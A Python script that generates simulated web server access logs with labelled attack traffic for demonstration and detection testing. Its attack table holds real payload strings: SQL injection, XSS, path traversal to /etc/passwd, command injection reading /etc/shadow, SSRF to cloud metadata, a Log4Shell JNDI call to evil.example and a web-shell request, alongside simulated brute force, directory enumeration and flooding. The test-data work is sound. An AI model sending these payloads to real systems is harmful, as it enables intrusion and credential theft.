"""生成带标注攻击流量的模拟访问日志，用于演示与测试（可复现）。"""
from __future__ import annotations

import random
from datetime import datetime, timedelta, timezone

NORMAL_PATHS = ["/", "/index.html", "/products", "/products?id=%d", "/api/v1/items?page=%d",
                "/static/app.js", "/static/style.css", "/about", "/search?q=laptop", "/cart"]
BROWSERS = ["Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/126.0 Safari/537.36",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5) Safari/605.1.15",
            "Mozilla/5.0 (X11; Linux x86_64; rv:127.0) Gecko/20100101 Firefox/127.0"]
ATTACKS = {
    "203.0.113.10": [  # SQL 注入 (sqlmap)
        ("GET", "/products?id=1%27%20OR%20%271%27=%271", 200),
        ("GET", "/products?id=1%20UNION%20SELECT%20username,password%20FROM%20users--", 500),
        ("GET", "/products?id=1;SELECT%20SLEEP(5)", 500),
        ("GET", "/products?id=-1%20UNION/**/SELECT%20table_name%20FROM%20information_schema.tables", 500)],
    "203.0.113.20": [  # XSS + 路径穿越（含双重编码）
        ("GET", "/search?q=%3Cscript%3Ealert(document.cookie)%3C/script%3E", 200),
        ("GET", "/search?q=%3Cimg%20src=x%20onerror=alert(1)%3E", 200),
        ("GET", "/download?file=..%252f..%252f..%252fetc%252fpasswd", 403),
        ("GET", "/download?file=../../../../proc/self/environ", 403)],
    "203.0.113.30": [  # RCE / SSRF / Log4Shell
        ("GET", "/ping?host=127.0.0.1;cat%20/etc/shadow", 500),
        ("GET", "/api/fetch?url=http://169.254.169.254/latest/meta-data/", 200),
        ("GET", "/?x=${jndi:ldap://evil.example/a}", 400),
        ("POST", "/upload/shell.php?cmd=eval(base64_decode($_POST[1]))", 404)],
}


def generate(seed: int = 7, normal: int = 600) -> list[str]:
    rng = random.Random(seed)
    start = datetime(2026, 12, 1, 9, 0, 0, tzinfo=timezone.utc)
    rows: list[tuple[datetime, str]] = []

    def add(t, ip, method, target, status, ua, size=None):
        size = rng.randint(200, 9000) if size is None else size
        rows.append((t, f'{ip} - - [{t.strftime("%d/%b/%Y:%H:%M:%S %z")}] '
                        f'"{method} {target} HTTP/1.1" {status} {size} "-" "{ua}"'))

    for _ in range(normal):
        t = start + timedelta(seconds=rng.uniform(0, 1800))
        path = rng.choice(NORMAL_PATHS)
        if "%d" in path:
            path %= rng.randint(1, 50)
        add(t, f"198.51.100.{rng.randint(1, 60)}", "GET", path,
            rng.choices([200, 304, 404], [90, 8, 2])[0], rng.choice(BROWSERS))

    for ip, reqs in ATTACKS.items():
        ua = "sqlmap/1.8.4#stable (https://sqlmap.org)" if ip.endswith(".10") else rng.choice(BROWSERS)
        t = start + timedelta(seconds=rng.uniform(100, 900))
        for method, target, status in reqs:
            t += timedelta(seconds=rng.uniform(1, 8))
            add(t, ip, method, target, status, ua)

    # 登录爆破后成功
    t = start + timedelta(minutes=12)
    for _ in range(25):
        t += timedelta(seconds=rng.uniform(0.5, 2))
        add(t, "203.0.113.40", "POST", "/api/login", 401, "python-requests/2.32", 43)
    add(t + timedelta(seconds=2), "203.0.113.40", "POST", "/api/login", 200, "python-requests/2.32", 512)

    # 目录枚举
    t = start + timedelta(minutes=20)
    words = ["admin", "backup", "old", "test", "dev", "config", "db", "tmp", "private", "api/v2",
             "console", "debug", "staging", "uploads", "logs", "secret", "dump", "portal", "cgi-bin", "panel"]
    for w in words:
        t += timedelta(seconds=rng.uniform(0.1, 0.6))
        add(t, "203.0.113.50", "GET", f"/{w}/", 404, "gobuster/3.6")
    for p in ["/.env", "/.git/config", "/wp-login.php", "/phpmyadmin/"]:
        t += timedelta(seconds=0.5)
        add(t, "203.0.113.50", "GET", p, 404, "gobuster/3.6")

    # 请求洪泛
    t = start + timedelta(minutes=25)
    for _ in range(300):
        t += timedelta(milliseconds=rng.randint(10, 40))
        add(t, "203.0.113.60", "GET", "/api/v1/items?page=1", 200, "Go-http-client/1.1")

    rows.sort(key=lambda r: r[0])
    return [line for _, line in rows]
